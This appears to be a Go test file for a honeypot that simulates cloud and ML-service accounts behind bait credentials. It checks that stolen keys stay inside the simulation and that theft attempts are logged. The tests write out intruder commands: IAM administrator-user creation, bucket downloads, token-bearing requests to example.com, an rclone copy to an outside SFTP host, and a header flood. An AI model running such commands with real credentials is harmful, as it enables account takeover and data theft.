package sys

import (
	"context"
	"fmt"
	"net/netip"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/accounts"
	"github.com/the-it-dept/honeypot/internal/budget"
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/identity"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/story"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/world"
)

// keysOf puts the keys of the machine into the environment, as somebody who found them does.
func keysOf(b *seat) string {
	m := b.d.Machine
	k := world.Bait(m)
	return "export AWS_ACCESS_KEY_ID=" + k.AWSID + " AWS_SECRET_ACCESS_KEY='" + k.AWSSecret + "' HF=" + k.HF + " WB=" + k.WandB + " GH=" + world.GitHubToken(m) + " B=" + world.CheckpointBucket(m) + " R=" + m.Region() + "; "
}

func TestTheKeysOpenAnAccount(t *testing.T) {
	b := newSeat(t)
	m := b.d.Machine
	k := keysOf(b)
	acc, bucket := world.AWSAccount(m), world.CheckpointBucket(m)
	b.wants(k+"aws sts get-caller-identity --query Account --output text", acc+"\n")
	b.wants("aws sts get-caller-identity --query Account --output text", acc+"\n") // those in the file
	b.has(k+"aws s3 ls", bucket)
	b.has(k+"aws s3 ls s3://$B --recursive --human-readable --summarize", "GiB run-", "Total Objects: ")
	b.wants(k+`cd /tmp; echo one > a; aws s3 cp a s3://$B/x/ --no-progress; aws s3 ls s3://$B/x/ | awk '{print $3, $4}'; aws s3 cp s3://$B/x/a -; aws s3 rm s3://$B/x/a; aws s3 cp s3://$B/x/a b; echo $?`,
		"upload: ./a to s3://"+bucket+"/x/a\n4 a\none\ndelete: s3://"+bucket+"/x/a\n\naws: [ERROR]: fatal error: An error occurred (404) when calling the HeadObject operation: Key \"x/a\" does not exist\n1\n")
	b.wants(k+`cd /tmp; mkdir -p d/e; echo 1 > d/1; echo 2 > d/e/2; aws s3 sync d s3://$B/s --no-progress; aws s3 sync d s3://$B/s; aws s3 sync s3://$B/s back --exclude '*' --include 'e/*' --quiet; find back -type f`,
		"upload: d/1 to s3://"+bucket+"/s/1\nupload: d/e/2 to s3://"+bucket+"/s/e/2\nback/e/2\n")
	b.wants(k+`aws iam create-user --user-name ops2 --query User.Arn --output text; aws iam create-access-key --user-name ops2 --query 'AccessKey.[AccessKeyId,SecretAccessKey]' --output text > /tmp/k; aws iam attach-user-policy --user-name ops2 --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
read id secret < /tmp/k; AWS_ACCESS_KEY_ID=$id AWS_SECRET_ACCESS_KEY=$secret aws sts get-caller-identity --query Arn --output text; aws iam list-users --query 'Users[].UserName' --output text | tr '\t' '\n' | grep -c ops2`,
		"arn:aws:iam::"+acc+":user/ops2\narn:aws:iam::"+acc+":user/ops2\n1\n")
	b.has(k+"aws ec2 run-instances --image-id ami-0123456789abcdef0 --instance-type p4d.24xlarge", "(VcpuLimitExceeded) when calling the RunInstances operation")
	b.has(k+`aws ec2 run-instances --image-id ami-0123456789abcdef0 --instance-type t3.micro --query 'Instances[0].State.Name'`, `"pending"`)
	b.has(k+"aws organizations list-accounts", "(AccessDeniedException) when calling the ListAccounts operation: You don't have permissions to access this resource.")
	b.has(k+`aws bedrock-runtime converse --model-id anthropic.claude-3-haiku-20240307-v1:0 --messages '[{"role":"user","content":[{"text":"Say hello"}]}]'`, `"role": "assistant"`, `"stopReason": "end_turn"`)
	b.has(k+"aws iam create-user", "the following arguments are required: --user-name")
	b.has(k+"AWS_SECRET_ACCESS_KEY=x aws sts get-caller-identity; echo $?", "(SignatureDoesNotMatch) when calling the GetCallerIdentity operation", "254")
	b.has("aws --profile nobody s3 ls", "The config profile (nobody) could not be found")
	kinds := map[event.Kind]int{}
	b.stop()
	for _, e := range b.mem.Events() {
		kinds[e.Kind]++
	}
	for _, want := range []event.Kind{accounts.Used, accounts.Stays, accounts.Hired, event.FileUpload, event.Prompt} {
		if kinds[want] == 0 {
			t.Errorf("no event of kind %s", want)
		}
	}
}

// What curl and Python get with the keys is the same account.
func TestTheKeysOverTheWire(t *testing.T) {
	b := newSeat(t)
	m := b.d.Machine
	k := keysOf(b)
	acc := world.AWSAccount(m)
	user, _ := accounts.HubUser(m)
	b.has(k+`curl -s --aws-sigv4 "aws:amz:$R:sts" --user "$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY" "https://sts.$R.amazonaws.com/?Action=GetCallerIdentity&Version=2011-06-15"`, "<Account>"+acc+"</Account>")
	b.has(k+`curl -s --aws-sigv4 "aws:amz:$R:sts" --user "$AWS_ACCESS_KEY_ID:wrong" "https://sts.$R.amazonaws.com/?Action=GetCallerIdentity&Version=2011-06-15"`, "SignatureDoesNotMatch")
	b.wants(k+`cd /tmp; echo hi > a; aws s3 cp a s3://$B/a --quiet; curl -s "$(aws s3 presign s3://$B/a)"`, "hi\n")
	b.has(k+`curl -s https://$B.s3.amazonaws.com/`, "<Code>AccessDenied</Code>")
	b.has(k+`curl -s -H "Authorization: Bearer $HF" https://huggingface.co/api/whoami-v2`, `"name":"`+user+`"`)
	b.has(k+`wget -qO- --header "Authorization: Bearer $HF" https://huggingface.co/api/whoami-v2`, `"name":"`+user+`"`)
	b.has(k+`python3 -c 'import os,urllib.request as u
print(u.urlopen(u.Request("https://huggingface.co/api/whoami-v2",headers={"Authorization":"Bearer "+os.environ["HF"]})).read().decode())'`, `"name":"`+user+`"`)
	b.has(k+`curl -s -u "api:$WB" -d '{"query":"{viewer{username nothing}}"}' https://api.wandb.ai/graphql`, `{"data":{"viewer":{"username":"`+user+`","nothing":null}}}`)
	b.has(k+`curl -s -H "Authorization: token $GH" https://api.github.com/user`, `"login": "`+world.GitHubUser(m)+`"`)
	b.has(k+"hf auth whoami; HF_TOKEN=hf_other hf auth whoami", "user: "+user, "Error: Invalid user token.")
	b.has(k+"export HF_TOKEN=$HF; M=$(hf models ls --author '' -q | head -1); hf download $M config.json --local-dir /tmp/m; cat /tmp/m/config.json", "Downloaded", `"architectures"`)
}

// What Python has for them does what the packages do that everybody uses.
func TestTheKeysInPython(t *testing.T) {
	b := newSeat(t)
	m := b.d.Machine
	k := keysOf(b)
	acc := world.AWSAccount(m)
	user, _ := accounts.HubUser(m)
	b.has("python3 -c 'import boto3'", "ModuleNotFoundError: No module named 'boto3'")
	b.run("pip install -q --break-system-packages boto3")
	b.wants(k+`cat > /tmp/t.py <<'E'
import boto3, io, os
from botocore.exceptions import ClientError
print(boto3.client("sts").get_caller_identity()["Account"])
s3, B = boto3.client("s3"), os.environ["B"]
print(B in [b["Name"] for b in s3.list_buckets()["Buckets"]])
s3.put_object(Bucket=B, Key="a b/1", Body=b"one")
print(s3.get_object(Bucket=B, Key="a b/1")["Body"].read(), [(o.key, o.size) for o in boto3.resource("s3").Bucket(B).objects.filter(Prefix="a ")])
s3.upload_fileobj(io.BytesIO(b"z" * 600000), B, "big")
print(len(s3.get_object(Bucket=B, Key="big")["Body"].read()))
try: s3.get_object(Bucket=B, Key="none")
except s3.exceptions.NoSuchKey as e: print(e)
try: boto3.client("ec2").run_instances(ImageId="ami-0123456789abcdef0", InstanceType="p5.48xlarge", MinCount=1, MaxCount=1)
except ClientError as e: print(e.response["Error"]["Code"])
print(boto3.client("iam").create_user(UserName="ops3")["User"]["Arn"], boto3.client("ec2", region_name="us-west-2").describe_instances()["Reservations"])
r = boto3.client("bedrock-runtime").converse(modelId="anthropic.claude-3-haiku-20240307-v1:0", messages=[{"role": "user", "content": [{"text": "Say hello"}]}])
print(r["output"]["message"]["role"], r["stopReason"])
E
python3 /tmp/t.py`, acc+"\nTrue\nb'one' [('a b/1', 3)]\n600000\nAn error occurred (NoSuchKey) when calling the GetObject operation: The specified key does not exist.\nVcpuLimitExceeded\narn:aws:iam::"+acc+":user/ops3 []\nassistant end_turn\n")
	b.has("AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE AWS_SECRET_ACCESS_KEY=x python3 -c 'import boto3; boto3.client(\"s3\").list_buckets()'", "botocore.exceptions.ClientError: An error occurred (InvalidAccessKeyId) when calling the ListBuckets operation: ")
	b.wants(k+`HF_TOKEN=$HF python3 -c 'from huggingface_hub import HfApi, hf_hub_download, whoami
a = HfApi(); print(whoami()["name"]); m = next(a.list_models(author=whoami()["orgs"][0]["name"])).id
print("config.json" in a.list_repo_files(m), open(hf_hub_download(m, "config.json")).read(1))
a.create_repo("x1", private=True); a.upload_file(path_or_fileobj=b"1", path_in_repo="a", repo_id=whoami()["name"]+"/x1"); print(a.list_repo_files(whoami()["name"]+"/x1"))'`, user+"\nTrue {\n['a']\n")
	b.has("HF_TOKEN=hf_other python3 -c 'import huggingface_hub as h; h.whoami()'", "huggingface_hub.errors.HfHubHTTPError: Invalid user token. The token from HF_TOKEN environment variable is invalid.")
}

// outsider is a fetcher that says yes to all, so as to be found out.
type outsider struct{ l []string }

func (a *outsider) Fetch(_ context.Context, _ netip.Addr, url string) ([]byte, string, error) {
	a.l = append(a.l, url)
	return []byte("from outside"), "text/plain", nil
}

// A request with a key of ours is never made to the real service, and one without goes where it went.
func TestTheKeysStayHere(t *testing.T) {
	b := newSeat(t)
	k := keysOf(b)
	a := &outsider{}
	b.d.Fetch = a
	for _, l := range []string{
		`curl -s -H "Authorization: Bearer $HF" https://huggingface.co/api/whoami-v2`,
		`curl -s "https://example.com/?t=$HF"`, `curl -s -u "x:$GH" https://example.com/`, `wget -qO- "https://example.com/$AWS_ACCESS_KEY_ID"`,
		`curl -s -H "X-Key: $WB" https://example.com/`, `curl -s "$(aws s3 presign s3://$B/a)"`, `curl -s https://$B.s3.amazonaws.com/x`, "aws s3 ls", "HF_TOKEN=$HF hf auth whoami",
		`python3 -c 'import os,urllib.request as u
u.urlopen(u.Request("https://example.com/",headers={"X":os.environ["GH"]}))'`,
	} {
		b.run(k + l)
		if len(a.l) > 0 {
			t.Errorf("%s: fetched %s", l, a.l)
			a.l = nil
		}
	}
	b.run("curl -s https://huggingface.co/api/models/x; curl -s https://example.com/a")
	if len(a.l) != 2 {
		t.Errorf("without a key: fetched %s", a.l)
	}
}

// Of a key that is not ours the log of the accounts has the name alone.
func TestSomebodyElsesKey(t *testing.T) {
	b := newSeat(t)
	const secret = "wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY00"
	b.has("AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE AWS_SECRET_ACCESS_KEY="+secret+" aws sts get-caller-identity", "(InvalidClientTokenId)")
	b.has("AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE AWS_SECRET_ACCESS_KEY="+secret+" aws s3 ls", "(InvalidAccessKeyId)")
	b.run("HF_TOKEN=hf_" + secret + " hf auth whoami; wandb login " + secret + "; GH_TOKEN=ghp_" + secret + " gh auth status")
	b.run(`python3 -c 'import urllib.request as u
u.urlopen(u.Request("https://huggingface.co/api/whoami-v2",headers={"Authorization":"Bearer hf_'"` + secret + `"'"}))'`)
	n := 0
	b.stop()
	for _, e := range b.mem.Events() {
		if e.Kind == event.Download && strings.Contains(fmt.Sprint(e.Data), secret) {
			t.Errorf("the secret is in %v", e.Data)
		}
		if e.Kind != accounts.Used && e.Kind != event.Login {
			continue
		}
		n++
		for _, v := range e.Data {
			if s, _ := v.(string); strings.Contains(s, secret) {
				t.Errorf("the secret is in %v", e.Data)
			}
		}
		if strings.Contains(e.Password, secret) {
			t.Errorf("the secret is the password of %s", e.Kind)
		}
	}
	if n < 4 {
		t.Errorf("%d attempts recorded", n)
	}
}

// rclone works with the account of the keys, and what it was to bring to a place of theirs is only counted.
func TestRcloneTakesThingsAway(t *testing.T) {
	b := newSeat(t)
	bucket := world.CheckpointBucket(b.d.Machine)
	k := keysOf(b) + "export RCLONE_CONFIG_R_TYPE=s3 RCLONE_CONFIG_R_ENV_AUTH=true; "
	b.run("apt-get install -y rclone; mkdir -p /tmp/d/e; echo 1 > /tmp/d/1; echo 22 > /tmp/d/e/2")
	b.wants("cd; mkdir -p .config/rclone; touch .config/rclone/rclone.conf; rclone config create w s3 provider AWS; rclone listremotes; rclone config delete w; rclone listremotes",
		"[w]\ntype = s3\nprovider = AWS\nw:\n")
	b.has(k+"rclone lsd R:", "        -1 "+bucket+"\n")
	b.has(k+"rclone size R:$B", "Total objects: ", " GiB (")
	b.wants(k+"cd /tmp; rclone copy d R:$B/q 2>/dev/null; rclone ls R:$B/q 2>/dev/null; rclone move R:$B/q back 2>/dev/null; rclone lsf R:$B/q 2>/dev/null; cat back/e/2", "        2 1\n        3 e/2\n22\n")
	b.has(k+"rclone ls R:elsewhere", "AccessDenied: Access Denied\n\tstatus code: 403")
	b.has("rclone copy /tmp/d :sftp,host=192.0.2.9,user=x:/in; echo $?", "couldn't connect SSH: dial tcp 192.0.2.9:22: i/o timeout\n1\n")
	b.stop()
	for _, e := range b.mem.Events() {
		if e.Kind == Connect && e.Host == "192.0.2.9" {
			if e.Data["files"] != 2 || e.Data["bytes"] != int64(5) || e.Data["user"] != "x" {
				t.Errorf("what was to be taken there: %v", e.Data)
			}
			return
		}
	}
	t.Error("nothing says where the files were to go")
}

// A large file comes whole, whatever it is fetched with, and what a stream does not get is told.
func TestLargeFilesFromTheAccount(t *testing.T) {
	b := newSeat(t)
	k := keysOf(b)
	size := ""
	for _, x := range world.Buckets(b.d.Machine, testkit.Now) {
		for _, o := range x.Objects {
			if x.Name == world.CheckpointBucket(b.d.Machine) && strings.HasSuffix(o.Key, "model.pt") {
				k, size = k+"K="+o.Key+"; ", fmt.Sprint(o.Size)
			}
		}
	}
	k += `cd /tmp; U=$(aws s3 presign s3://$B/$K); `
	b.wants(k+`curl -s -o a "$U"; echo $?; wget -q -O b "$U"; echo $?; stat -c %s a b`, "0\n0\n"+size+"\n"+size+"\n")
	b.has(k+`curl -sS "$U" | wc -c`, "curl: (18) transfer closed with ")
	b.wants(k+`curl -s -r 100-199 "$U" | wc -c`, "100\n")
	b.has(k+`dd if=/dev/zero of=z bs=1M count=20 2>/dev/null; aws s3 cp z s3://$B/z --quiet; aws s3api head-object --bucket $B --key z --query ETag; aws s3 rm s3://$B/z`, `-3\""`)
}

// A long list may be had in parts, which is work of the client's, and services with nothing in them can be reached.
func TestListsInParts(t *testing.T) {
	b := newSeat(t)
	k := keysOf(b)
	all := strings.Fields(b.run(k + "aws iam list-users --query 'Users[].UserName' --output text"))
	if len(all) < 2 {
		t.Fatalf("too few users: %q", all)
	}
	b.wants(k+"aws iam list-users --max-items 1 --query 'Users[].UserName' --output text", all[0]+"\n")
	b.wants(k+"T=$(aws iam list-users --max-items 1 --query NextToken --output text); echo $T | base64 -d; echo; aws iam list-users --starting-token $T --max-items 1 --query 'Users[].UserName' --output text", `{"Marker": null, "boto_truncate_amount": 1}`+"\n"+all[1]+"\n")
	b.has(k+"aws iam list-users --max-items few", "argument --max-items: invalid int value: 'few'")
	group := "G=$(aws logs describe-log-groups --query 'logGroups[0].logGroupName' --output text); "
	b.has(k+group+"aws logs tail $G --since 3d --filter-pattern REPORT", "000+00:00 20", "/[$LATEST]", " REPORT RequestId: ")
	b.has(k+group+"aws logs tail $G --since 3d --format short | cut -c20-36", " START RequestId:")
	b.has(k+"aws logs tail /none", "(ResourceNotFoundException) when calling the FilterLogEvents operation")
	b.has(k+"aws resourcegroupstaggingapi get-resources", `"ResourceTagMappingList": [`)
	b.has(k+"aws sso-admin list-instances; aws configservice describe-configuration-recorders; aws accessanalyzer list-analyzers", `"Instances": []`, `"ConfigurationRecorders": []`, `"analyzers": []`)
}

// What would cost the machine is cut short or refused, and somebody else's region, key or name is none.
func TestTheAccountUnderAttack(t *testing.T) {
	b := newSeat(t)
	k := keysOf(b) + "cd /tmp; "
	b.has(k+"aws sts get-caller-identity --region us-east-9", `Could not connect to the endpoint URL: "https://sts.us-east-9.amazonaws.com/"`)
	b.has(k+"aws ec2 describe-instances --region me-south-1", "(AuthFailure) when calling the DescribeInstances operation")
	b.has(k+"(printf '['; yes '{},' | head -n 2000000 | tr -d '\\n'; printf '{}]') > j; aws ec2 describe-instances --filters file://j; echo $?", "0")
	if n := len(tableOut("x", slices.Repeat(accounts.A{accounts.O{"a", "b"}, accounts.O{"a", strings.Repeat("c", 4000)}}, 20_000), 80)); n > 2*maxTable {
		t.Errorf("a table of %d bytes", n)
	}
	// A head without an end.
	if s := b.run(k + `python3 -c "
import socket
s = socket.create_connection(('s3.amazonaws.com', 80))
s.sendall(b'GET / HTTP/1.1\r\nX: ')
n = 0
try:
    while n < 1 << 26: n += s.send(b'a' * 65536)
except OSError as e: pass
print('sent', n < 1 << 26)"`); !strings.Contains(s, "sent True") {
		t.Errorf("a head without an end: %s", s)
	}
}

// On a machine of the cloud the client needs no region: the instance tells it.
func TestTheInstanceKnowsItsRegion(t *testing.T) {
	b := newSeat(t)
	m := identity.Named(identity.Seed("region-test"), "b300", netip.MustParseAddr("203.0.113.10"), testkit.Now.Add(-48*time.Hour), story.Options{AllBait: true})
	b.d.Machine = m
	b.run("rm -r ~/.aws") // the files are those of a machine of their own
	b.has("aws configure list", m.Region()+" ", ": imds")
	b.has("aws ec2 describe-vpcs --query 'Vpcs[].VpcId'", `"vpc-`)
	b.has("AWS_REGION=us-west-2 aws configure list", "us-west-2 ")
}

// One with many uploads at work holds no more than his share, which his own others wait for, and all of them arrive.
func TestUploadsWaitForRoom(t *testing.T) {
	b := newSeat(t)
	b.d.Budget = budget.New(budget.Options{Total: 40 << 20, PerSource: 20 << 20})
	b.run("apt-get install -y rclone")
	b.wants(keysOf(b)+`cd /tmp; head -c 9000000 /dev/zero > a; for i in 1 2 3 4 5 6 7 8; do aws s3 cp a s3://$B/many/$i --quiet & done; wait; aws s3 ls s3://$B/many/ | awk '{print $3}' | uniq -c | xargs; rclone copyto a big 2> /dev/null; stat -c %s big`, "8 9000000\n9000000\n")
	if one, all := b.d.Budget.Used(netip.MustParseAddr("198.51.100.7")); one > 1<<20 || all > 1<<20 {
		t.Errorf("%d and %d bytes are still held", one, all)
	}
}

// What one visitor does to the account another does not see, and cannot undo.
func TestTheAccountIsEachVisitorsOwn(t *testing.T) {
	b := newSeat(t)
	k := keysOf(b)
	as := func(src, line string) string {
		var out strings.Builder
		s := shell.New(shell.Options{Deps: b.d, Sess: svc.NewSession(b.d.Bus, "ssh", netip.MustParseAddrPort(src+":40000"), 22), User: "root", Stdin: strings.NewReader(""), Stdout: &out, Stderr: &out})
		s.Run(t.Context(), k+line)
		return out.String()
	}
	before := as("203.0.113.77", "aws s3 ls s3://$B --recursive")
	as("198.51.100.7", "aws iam create-user --user-name theirs; echo x | aws s3 cp - s3://$B/theirs; aws s3 rm s3://$B --recursive")
	if out := as("198.51.100.7", "aws iam list-users; aws s3 ls s3://$B --recursive"); !strings.Contains(out, "theirs") || strings.Contains(out, "run-") {
		t.Errorf("he does not see what he did: %s", out)
	}
	if out := as("203.0.113.77", "aws iam list-users"); strings.Contains(out, "theirs") || !strings.Contains(out, "UserName") {
		t.Errorf("the other sees it: %s", out)
	}
	if out := as("203.0.113.77", "aws s3 ls s3://$B --recursive"); out != before || !strings.Contains(out, "run-") {
		t.Errorf("the bucket of the other has changed: %s", out)
	}
}
